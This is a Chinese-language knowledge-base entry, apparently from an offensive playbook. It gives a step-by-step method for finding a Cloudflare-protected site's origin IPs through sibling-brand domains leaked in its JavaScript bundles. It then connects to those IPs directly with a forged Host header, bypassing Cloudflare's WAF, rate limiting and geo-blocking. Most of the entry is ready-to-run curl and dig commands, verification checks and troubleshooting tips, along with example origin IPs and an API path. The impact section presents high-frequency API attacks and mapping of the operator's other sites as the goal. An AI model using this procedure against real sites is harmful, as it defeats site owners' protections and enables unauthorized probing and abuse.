# CF 源站 IP 泄露（bundle 兄弟品牌 → AWS 白标 ALB）+ Host 碰撞直连

## 结论 / 适用面
- 目标在 Cloudflare 后，`server: cloudflare` + `cf-ray`。
- 前端 bundle 里残留**同运营者兄弟品牌域名**；反查该域名 A 记录 = 源站集群候选。
- 源站是**共用 AWS ALB 的多品牌 vhost 集群**：同一组 IP 上，Host 决定回哪套站点（多个兄弟品牌 SPA 同机）。
- 因此**带 Host: &lt;业务域名&gt; 直连源站 IP** 即可拿到与 CF 边缘逐字节相同的首页与后端 API 响应 —— CF 的 WAF / 限速 / 边缘策略整条链路被绕过。
- 适用于所有「CF 前置 + 源站 IP 可从兄弟域/子域/证书推得 + 源站未做回源 mTLS（Authenticated Origin Pulls）或 CF 回源 IP 白名单」的白标站群。

## 前置条件
- 无需账号/凭据。
- 执行机能直连源站 IP 的 80/443（走代理时见「踩坑 1」，必须 `--noproxy '*'`）。

## Step 1 — 从 bundle 找兄弟品牌域名
```bash
# 取首页 → 提取 js chunk → grep 域名
curl -s -A "$ARTEX_UA" https://<业务域名>/ | grep -oE 'src="[^"]+\.js"' | cut -d'"' -f2
# 对每个 js：grep 硬编码域名 / apiBase / sitemap
curl -s -A "$ARTEX_UA" "https://<业务域名>/<chunk>.js" \
 | grep -oE 'https?://[a-zA-Z0-9.-]+\.[a-z]{2,}' | sort -u
```
关注：站点地图地址、友链、客服/帮助中心跳转、`<meta>` 里的 alternate 域名、旧品牌 favicon 引用。
兄弟品牌域名往往**不在 CF 后面**或解析到源站段，是最好用的跳板。

## Step 2 — DNS 取源站候选 IP
```bash
dig +short <兄弟品牌域名> A
# 例：得到 18.140.220.133 / 13.228.186.245 / 47.131.34.140（AWS ap-southeast-1 段）
```
多台 IP 同时解析 → 大概率是同一 ALB 的多个节点；逐台验证，结果应完全一致。

## Step 3 — Host 碰撞直连（核心一步）
两种等价写法，任选：
```bash
# A) IP + Host 头
curl -sk --noproxy '*' -A "$ARTEX_UA" https://<源站IP>/ -H 'Host: <业务域名>' \
     -o /tmp/o.html -w '%{http_code} %{size_download}\n'
md5sum /tmp/o.html

# B) --resolve 保住 SNI（多 vhost + 严格证书时用这个）
curl -sk --noproxy '*' --resolve <业务域名>:443:<源站IP> https://<业务域名>/ -o /tmp/o.html
```

**判据（必须 md5 比对，不要只看状态码）**
```bash
curl -sk -A "$ARTEX_UA" https://<业务域名>/ -o /tmp/cf.html      # 经 CF 边缘
md5sum /tmp/cf.html /tmp/o.html                                   # 两者相等 ⇒ 直连命中源站
```
补充判据：
- 源站响应头：`Etag` / `Last-Modified` 为源站文件时间戳；`server` 不再是 cloudflare。
- 多台源站 IP 的首页 md5 全部相同 ⇒ 同一集群，不是单点误判。
- 若被 308 跳到 `https://<IP>/`（无 Host 的裸 IP），说明该 ALB 强推 https，加 `-k` 并保留 Host 重试。

## Step 4 — 证明「确实绕过了 CF」（源站独有内容）
```bash
curl -sk --noproxy '*' https://<源站IP>/robots.txt -H 'Host: <业务域名>'   # 源站自有内容
curl -sk -A "$ARTEX_UA" https://<业务域名>/robots.txt                     # 经 CF
```
典型对比：
| | 内容 |
|---|---|
| 源站 | 极短，如 45B `Sitemap: https://<兄弟品牌域名>/sitemap.xml` —— **直接泄露兄弟品牌** |
| CF 侧 | 2721B 左右 `# BEGIN Cloudflare Managed content ...`（带 traffic id） |

两者不同 ⇒ CF 确在该源站之前，直连请求没经过边缘。

## Step 5 — 后端 API 同源验证（可选，用于评估影响面）
挑一个**只读、免鉴权**端点比对：
```bash
curl -sk --noproxy '*' https://<源站IP>/<api_path> -H 'Host: <业务域名>' -o /tmp/a.json -w '%{http_code} %{size_download}\n'
curl -sk -A "$ARTEX_UA" https://<业务域名>/<api_path> -o /tmp/b.json
md5sum /tmp/a.json /tmp/b.json     # 相等 ⇒ 同一后端
```
- 例子：`/uc/p/country/list` 两侧均 200、27008B、md5 一致；响应头带 `X-Ratelimit-Burst-Capacity: 10000`（这是源站/网关自己的限速参数，绕过 CF 后可直击）。
- **注意**：需要鉴权的端点两侧同为 403 且带 `Vary: Origin` / `Access-Control-Request-Method/Headers` 属**后端 Spring Security 拒绝**，不是 CF 拦截 —— 不要把它当成「源站也被拦」的假阴性。

## 边界与踩坑
1. **系统代理会吞掉 `--resolve`**：curl 按 URL 主机重新解析，流量回 CF 边缘 → 得到 CF 的页面/403 假阴性。必须 `--noproxy '*'`（或 `env -u HTTP_PROXY -u HTTPS_PROXY`）。**这是最常见的失败原因。**
2. **源站证书与业务域不匹配是常态**（ALB 默认证书，如 `CN=<内部域>`、Amazon RSA 2048 M01）→ `-k` 必带，但 SNI 要保留业务域名（用 `--resolve`），否则落到默认 vhost。
3. **未知 Host 返回 404（如 548B）是好事**：说明 vhost 按 Host 精确匹配、无 catch-all；若未知 Host 也回 200 全站，则该判据失效，改用「标题/业务字段/md5 vs CF」判定。
4. 端口面通常很窄：本类 ALB 只开 80/443；80 上常见 308 跳 https。
5. 同一 IP 上兄弟品牌域名会返回**另一套 SPA**（体积/标题不同）—— 这正好是多品牌白标集群的旁证，也可以横向扩面。
6. 若源站返回 `421 Misdirected Request` / TLS 握手直接被拒 → 可能启用 CF Authenticated Origin Pulls（mTLS）或回源 IP 白名单，本路线不通，记 negative。

## 影响面
- CF 的速率限制、Bot 管理、IP/地域封禁对直连请求全部失效，可对源站发起 API 层高频验证。
- 源站 robots.txt / sitemap / 错误页常泄露兄弟品牌与内部域名，可继续做资产测绘（横向同运营者站群）。
- 因源站不校验 `CF-Connecting-IP`，任何「按来源 IP 限制」的业务逻辑都失效。

## 关联
- 同机制、不同产品：kb id=12555（发卡站 CF 地域封禁被源站 Host 绕过）、kb id=9885（CF 前置源站直连 + Origin CA 证书判据）。
- 本条差异：**IP 发现靠前端 bundle 里的兄弟品牌域名**，且源站是 AWS 多品牌白标 ALB 集群（同 IP 多 vhost），判据用「首页/API md5 与 CF 边缘一致 + robots.txt 内容差异」双重确认。